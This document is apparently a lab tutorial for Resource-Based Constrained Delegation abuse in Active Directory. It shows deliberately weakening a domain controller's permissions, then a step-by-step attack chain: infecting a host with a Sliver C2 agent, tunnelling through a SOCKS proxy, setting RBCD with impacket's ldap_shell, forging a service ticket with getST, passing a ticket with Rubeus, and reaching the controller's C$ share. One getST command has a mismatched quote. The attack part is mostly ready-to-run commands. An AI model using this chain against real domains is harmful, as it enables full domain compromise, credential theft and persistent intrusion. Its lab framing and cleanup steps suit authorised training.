<details><summary>Preparing for RBCD</summary>  

### Step 0: Preparing Attacker tools
- [C2 Server](https://sliver.sh/docs?name=Getting+Started)
- [proxychains](https://github.com/haad/proxychains?tab=readme-ov-file#installation)
- [impacket](https://github.com/fortra/impacket?tab=readme-ov-file#setup)

### Step 1: Create a computer account  
  
As a domain admin, create a computer account with the powershell command below (replace DC= with actual domain):  
  
`New-ADComputer -Name "RBCDCOMPUTER" -SamAccountName "RBCDCOMPUTER$" -AccountPassword (ConvertTo-SecureString "P@ssw0rdP@ssw0rd" -AsPlainText -Force) -Enabled $true -Path "OU=Computers,DC=<DOMAINNAME>,DC=com"`

## Step 2: Grant computer account permissions to AD server
  
Right click your domain controller > Properties

![image](https://github.com/user-attachments/assets/f3a4891c-1452-4693-a470-87373d874e97)

Navigate to Security tab > click Add > Add your newly created computer account > click Advanced > click your newly created computer account > click Edit  
  
You can now make a choice, to grant specific rights required only for RBCD, GenericWrite, or GenericAll
  
**Choice 1: Grant specific rights required for RBCD**  
- Tick `Read msDS-AllowedToActOnBehalfOfOtherIdentity`  
- Tick `Write msDS-AllowedToActOnBehalfOfOtherIdentity`  
  
**Choice 2: Grant GenericWrite**  
- Tick `Write all properties`  
  
**Choice 3: Grant GenericAll**  
- Tick `Full control`

Then click OK for everything.

</details>

<details><summary>Attacking via Exploiting RBCD</summary>  

### Step 1
[Infect a machine with C2 agent](https://sliver.sh/docs?name=HTTPS+C2) and [start socks proxy](https://sliver.sh/docs?name=Reverse+SOCKS)

### Step 2
Configure proxychains /etc/proxychains.conf file to point to socks proxy server  
`sudo nano /etc/proxychains.conf`

### Step 3
Connect using impacket's ldap_shell, then set RBCD on domain controller  
`proxychains4 ldap_shell <domain/newComputerAccount$>`  
`set_rbcd <domainController> <newComputerAccount$>`

### Step 4
Exit ldap_shell, use impacket's getST to request for service ticket of domain controller  
`proxychains4 python3 getST.py -dc-ip <domainController IP> '<domain>/<newComputerAccount>':'<password>' -spn 'LDAP/<domainController.domain.name> -impersonate 'domainController$>'`  

### Step 5
Set environment variable KRB5CCNAME to point impacket scripts to the saved ccache file    
**You MUST put \ before the $ in the ccache file name, otherwise it'll return an error.**    
`export KRB5CCNAME=/home/kali/impacket/examples/<ccache file name>`

![image](https://github.com/user-attachments/assets/d434c5bc-b8cd-4f2f-bd9f-6b88a4e51a78)
  

### Step 6
With the returned hash, you can now request for a TGT and pass the ticket using Rubeus.  
`execute-assembly exe/Rubeus.exe asktgt /user:<domain admin> /domain:<domain> /aes256:<aes256 hash> /ptt`

### Step 7
Verify that you can now access the domain controller's filesystem, since you should now be domain admin.  
`ls \\<domainController>\C$`

</details>

<details><summary>Cleanup</summary>  
   
Cleanup msDS-AllowedToActOnBehalfOfOtherIdentity by logging in using ldap_shell as the newly created computer account, then clean up.  
`proxychains4 ldap_shell <newComputerAccount$>`  
`clear_rbcd <domainController$>`

</details>


<details><summary>Troubleshooting</summary>  

If you run into the error that Kali can't find the ccache file, LOOK AT YOUR EXPORT COMMAND.  
  
You need to put a \ before $ in your .ccache file name!  

![image](https://github.com/user-attachments/assets/d434c5bc-b8cd-4f2f-bd9f-6b88a4e51a78)

</details>